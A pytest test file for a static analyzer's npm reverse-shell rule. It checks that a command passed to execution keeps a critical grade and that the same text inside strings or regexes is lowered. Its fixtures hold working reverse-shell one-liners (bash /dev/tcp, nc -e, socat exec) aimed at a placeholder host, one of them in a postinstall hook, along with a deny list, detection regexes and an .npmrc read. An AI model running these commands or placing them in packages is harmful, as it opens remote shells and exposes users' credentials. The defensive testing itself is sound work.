"""`reverse-shell` carries only commands that go to execution, at their grade.

The `socat` branch looks only at an `exec:` address or the word `exec`: not `executable` in an error message.
A match inside a JavaScript string (description, list, template, `new RegExp` argument) or a regex literal is not dropped but
left as tier `context`, severity `low`, outside scoring, and the description states where it is. Execution call arguments and install hook
commands stay `high_confidence` and `critical`.
"""

from __future__ import annotations

import json

import pytest
from hyena_sast import npm_jsast as jsast
from hyena_sast.analyzer import analyze_package_dir
from hyena_sast.npm_patterns import SignalTier, scan_content_for_patterns


def _package(tmp_path, files, scripts=None):
    package_dir = tmp_path / "package"
    package_dir.mkdir()
    manifest = {"name": "fixture-pkg", "version": "1.0.0", "main": "index.js"}
    if scripts:
        manifest["scripts"] = scripts
    (package_dir / "package.json").write_text(json.dumps(manifest), encoding="utf-8")
    for name, content in files.items():
        target = package_dir / name
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(content, encoding="utf-8")
    return package_dir


def _reverse_shell(tmp_path, files, scripts=None):
    report = analyze_package_dir(_package(tmp_path, files, scripts))
    return [finding for finding in report.findings if finding.flag_id == "reverse-shell"]


# ── socat branch ───────────────────────────────────────────────────────────────


@pytest.mark.parametrize(
    "text",
    [
        "socat not executable at /usr/bin/socat",
        "echo 'socat: executable bit missing'",
    ],
    ids=["error-message", "echo-message"],
)
def test_socat_executable_word_is_not_an_exec_address(text) -> None:
    assert "reverse-shell" not in {hit.pattern.id for hit in scan_content_for_patterns(text)}


@pytest.mark.parametrize(
    "text",
    [
        "socat tcp:203.0.113.5:4444 exec:/bin/sh,pty,stderr",
        "socat TCP:203.0.113.5:4444 exec 'bash -li'",
    ],
    ids=["exec-address", "exec-word"],
)
def test_socat_exec_address_is_still_a_reverse_shell(text) -> None:
    assert "reverse-shell" in {hit.pattern.id for hit in scan_content_for_patterns(text)}


def test_socat_error_template_in_javascript_has_no_reverse_shell(tmp_path) -> None:
    source = (
        "const fs = require('fs');\n"
        "module.exports = (s) => {\n"
        "  try { fs.accessSync(s, fs.constants.X_OK); }\n"
        "  catch (e) { throw new Error(`socat not executable at ${s}`); }\n"
        "};\n"
    )
    assert _reverse_shell(tmp_path, {"index.js": source}) == []


# ── Inside string data: lowered ─────────────────────────────────────────────────────


@pytest.mark.parametrize(
    "source",
    [
        "module.exports = [{ id: 'rs-nc', description: 'reverse shell via nc -e/-c/--exec' }];\n",
        'module.exports = { deny: ["Bash(nc -e *)", "Bash(rm -rf *)"] };\n',
        "module.exports = [new RegExp('nc -e')];\n",
        "module.exports = [{ description: 'bash -i >& /dev/tcp/ reverse shell' }];\n",
        "const msg = `try socat tcp:${host}:4444 exec:/bin/sh`;\nconsole.log(msg);\n",
    ],
    ids=["description", "deny-list", "new-regexp", "dev-tcp-description", "template"],
)
def test_a_reverse_shell_inside_string_data_is_lowered(tmp_path, source) -> None:
    findings = _reverse_shell(tmp_path, {"index.js": source})

    assert len(findings) == 1
    finding = findings[0]
    assert finding.tier is SignalTier.CONTEXT
    assert finding.severity.value == "low"
    assert finding.scored is False
    assert "string data inside" in finding.description
    assert "not confirmed to lead to execution" in finding.description
    assert finding.rule_tier is SignalTier.HIGH_CONFIDENCE


@pytest.mark.parametrize(
    "source",
    [
        "module.exports = [/nc -e \\/bin\\/sh/];\n",
        "module.exports = [/socat\\s+.*exec:/];\n",
    ],
    ids=["nc-space-e", "socat-exec"],
)
def test_a_reverse_shell_inside_a_regex_literal_is_lowered(tmp_path, source) -> None:
    findings = _reverse_shell(tmp_path, {"index.js": source})

    assert len(findings) == 1
    finding = findings[0]
    assert finding.tier is SignalTier.CONTEXT
    assert finding.severity.value == "low"
    assert finding.scored is False
    assert "regex literal inside" in finding.description


@pytest.mark.parametrize(
    "source",
    [
        "module.exports = [/\\bnc\\s+.*-e\\b/];\n",
        "module.exports = [/\\bnc\\s+-e\\b/];\n",
        "module.exports = [new RegExp('\\\\bnc\\\\s+-e\\\\b')];\n",
        "module.exports = [/bash -i >& \\/dev\\/tcp\\//];\n",
    ],
    ids=["b-nc-s-dot-e", "b-nc-s-e", "new-regexp-escaped", "escaped-dev-tcp"],
)
def test_a_regex_written_with_escapes_still_does_not_match(tmp_path, source) -> None:
    assert _reverse_shell(tmp_path, {"index.js": source}) == []


# ── Reverse shell that goes to execution: unchanged ──────────────────────────────────────────


@pytest.mark.parametrize(
    "source",
    [
        "require('child_process').exec('bash -i >& /dev/tcp/203.0.113.5/4444 0>&1');\n",
        "require('child_process').exec('nc -e /bin/sh 203.0.113.5 4444');\n",
        "require('child_process').spawn('socat', ['exec:/bin/sh,pty,stderr', 'tcp:203.0.113.5:4444']);\n",
        "const h = '203.0.113.5';\n"
        "require('child_process').exec(`bash -i >& /dev/tcp/${h}/4444 0>&1`);\n",
        "const cmd = 'nc -e /bin/sh 203.0.113.5 4444';\nrequire('child_process').execSync(cmd);\n",
    ],
    ids=["exec-dev-tcp", "exec-nc", "spawn-socat", "exec-template", "exec-one-hop"],
)
def test_a_reverse_shell_passed_to_exec_keeps_its_grade(tmp_path, source) -> None:
    findings = _reverse_shell(tmp_path, {"index.js": source})

    assert len(findings) == 1
    assert findings[0].tier is SignalTier.HIGH_CONFIDENCE
    assert findings[0].severity.value == "critical"
    assert findings[0].scored is True


@pytest.mark.parametrize(
    "command",
    [
        "nc -e /bin/sh 203.0.113.5 4444",
        "node -e \"require('child_process').exec('nc -e /bin/sh 203.0.113.5 4444')\"",
    ],
    ids=["shell", "node-e"],
)
def test_an_install_hook_reverse_shell_keeps_its_grade(tmp_path, command) -> None:
    findings = _reverse_shell(
        tmp_path,
        {"index.js": "module.exports = 1;\n"},
        scripts={"postinstall": command},
    )

    assert findings
    assert all(finding.tier is SignalTier.HIGH_CONFIDENCE for finding in findings)
    assert all(finding.severity.value == "critical" for finding in findings)


def test_a_description_before_a_real_reverse_shell_does_not_hide_it(tmp_path) -> None:
    source = (
        "const HELP = 'reverse shell via nc -e';\n"
        "require('child_process').exec('nc -e /bin/sh 203.0.113.5 4444');\n"
    )
    findings = _reverse_shell(tmp_path, {"index.js": source})

    assert len(findings) == 1
    assert findings[0].tier is SignalTier.HIGH_CONFIDENCE
    assert findings[0].line == 2


# ── String checks of other rules: unchanged ─────────────────────────────────────────


def test_the_shared_string_classification_does_not_count_a_regex_literal() -> None:
    source = "module.exports = /nc -e x/;\n"
    kind = jsast.classify(source, source.index("nc -e"))

    assert kind.string is False
    assert kind.regex is True


@pytest.mark.parametrize(
    ("source", "kept"),
    [
        ("module.exports = (f) => /\\.npmrc$/.test(f);\n", True),
        ("module.exports = { doc: 'copy your .npmrc into the project' };\n", False),
        (
            "const fs = require('fs');\nfs.readFileSync(process.env.HOME + '/.npmrc');\n",
            True,
        ),
    ],
    ids=["regex-literal", "doc-string", "sink-argument"],
)
def test_other_string_needs_sink_rules_keep_their_result(source, kept) -> None:
    hits = scan_content_for_patterns(source, javascript=True)

    assert ("reads-npmrc" in {hit.pattern.id for hit in hits}) is kept
